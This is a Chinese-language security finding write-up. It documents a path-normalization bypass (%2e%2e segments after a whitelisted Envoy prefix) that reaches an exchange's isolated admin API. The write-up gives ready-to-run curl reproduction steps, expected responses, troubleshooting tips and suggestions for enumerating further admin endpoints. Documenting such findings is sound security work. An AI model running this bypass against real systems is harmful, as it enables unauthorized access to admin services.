# Envoy 前缀白名单 + %2e%2e 归一化：路由隔离逃逸（access-control validate control）

## 原理

边缘代理（Envoy）的 route 匹配发生在**百分号解码与点段折叠之前**，而 rewrite 后的路径在上游
（admin Next 应用 / 其前置网关）会再做一次 `%2e%2e` 解码 + `..` 折叠。于是：

```
边缘看到的路径：  /api/v2/applogic/%2e%2e/%2e%2e/api/health     -> 命中白名单前缀 /api/v2/applogic/*
上游收到的路径：  /api/v2/applogic/../../api/health
上游归一化后：    /api/health                                   -> 落在 admin 应用的 /api 命名空间
```

即“会员可路由的 applogic 前缀”被当成跳板，穿越到 exchange 宿主上**本不可路由**的 admin 应用。
注意：ext_authz 也按原始前缀（applogic）判定，所以需要**会员会话**，不是匿名。

## 前提

1. 目标为 Envoy 前置的多宿主交易所：exchange 宿主只放行部分前缀（本案 `/api/v2/applogic/*`），
   `/api/*` 直连是边缘 route-miss 404。
2. 白名单前缀被 rewrite 到 admin 应用（Next.js），且 admin 应用内同样有 `/api/*` 路由。
3. 任一有效会员会话（本案 `Cookie: _barong_session`）。
4. `curl --path-as-is --noproxy '*'`（关键：客户端/代理归一化会毁掉 `..`）。

## 复现

```bash
T=https://<TARGET>
C='Cookie: _barong_session=<member>'      # 先 GET /api/v2/barong/resource/users/me 确认 200

# 0) 会话验活
curl --noproxy '*' -sS -o /dev/null -w '%{http_code} %{size_download}\n' \
  -H "$C" "$T/api/v2/barong/resource/users/me"

# 1) 基线：直连 admin 路径在 exchange 边缘被路由隔离吞掉
curl --noproxy '*' --path-as-is -sS -o /dev/null -w '%{http_code} %{size_download}\n' \
  -H "$C" "$T/api/health"
# 期望：404 0 （Content-Length: 0 的 route-miss）

# 2) 逃逸：%2e%2e 逐段向上 == 白名单前缀的段深度（/api/v2/applogic = 3 段，故 ../.. 回到 /api）
curl --noproxy '*' --path-as-is -sS -D - -H "$C" \
  "$T/api/v2/applogic/%2e%2e/%2e%2e/api/health"
# 期望：200，application/json，{"status":"ok","timestamp":"..."}（54B）

# 3) 业务 handler：admin 应用中间件要求登录，307 的 callbackUrl 回显归一化后的真实路径
curl --noproxy '*' --path-as-is -sS -D - -o /dev/null -H "$C" \
  "$T/api/v2/applogic/%2e%2e/%2e%2e/api/users/search"
# 期望：307，Location: /api/auth/signin?callbackUrl=%2Fapi%2Fusers%2Fsearch

curl --noproxy '*' --path-as-is -sS -D - -o /dev/null -H "$C" \
  "$T/api/v2/applogic/%2e%2e/%2e%2e/api/finance/adjustments"
# 期望：307，callbackUrl=%2Fapi%2Ffinance%2Fadjustments

# 4) 匿名对照：ext_authz 仍按原始 applogic 前缀判定
curl --noproxy '*' --path-as-is -sS -i \
  "$T/api/v2/applogic/%2e%2e/%2e%2e/api/health"
# 期望：401，36B，{"errors":["authz.invalid_session"]}

# 5) 反例（不要用这些形态做判据：它们不归一化）
#    /api/v2/applogic/..%2f..%2f/api/health   -> 252KB Next 404 页
#    /api/v2/applogic/..;/..;/api/health      -> 同上
#    /api/v2/applogic/%2e%2e/%2e%2e/health    -> 同上
```

## 判据

| 项 | 成立表现 | 不成立/误判 |
|---|---|---|
| 路由隔离存在 | 直连 `/api/health` = 404 + `Content-Length: 0` | 直连已 200 → 无隔离，本原语无意义 |
| 逃逸成立 | `%2e%2e` 形态 = 200 JSON（健康检查）或 307 带真实 callbackUrl | 252KB Next 404 页 → 未归一化变体 |
| 会话前置 | 匿名同形态 = 401/36B `authz.invalid_session` | 匿名 200 → 升级为未授权漏洞，重定级 |
| 深度 | `%2e%2e` 段数按白名单前缀段数计算，多/少一段都落到别处 | 段数错 → 404 |

## 影响与边界

- 已证：边缘路由隔离被打穿（admin 应用的健康检查/会话端点可读），并可作为**后续 handler 鉴权缺口的放大器**。
- 未证：admin 应用自身 NextAuth 中间件拦截了全部敏感 handler（`/api/users/search`、`/api/finance/*`、
  `/api/custody/*` 全部 307 → /api/auth/signin），本轮未取得任何业务数据，故定级 low。
- 后续可做：用该原语枚举 admin 应用 `/api/*` 命名空间，寻找不走 NextAuth 的 handler（健康检查类已知会 200）。

## 常见失败原因

1. 忘了 `--path-as-is`：curl/编程语言 HTTP 库会先折叠 `..`，请求根本没带编码段。
2. 走了代理：`--noproxy '*'` 缺失，代理会归一化或改写。
3. 会话无效：ext_authz 只认白名单前缀的会员态，401/36B 先回去刷会话。
4. 段数算错：以白名单前缀的实际段深为准（例如 `/api/v2/applogic` → `../..` 回到 `/api`）。
5. 用 `..%2f`/`..;/` 代替 `%2e%2e/`：这两类不触发同样的折叠，只得到 Next 404 页。
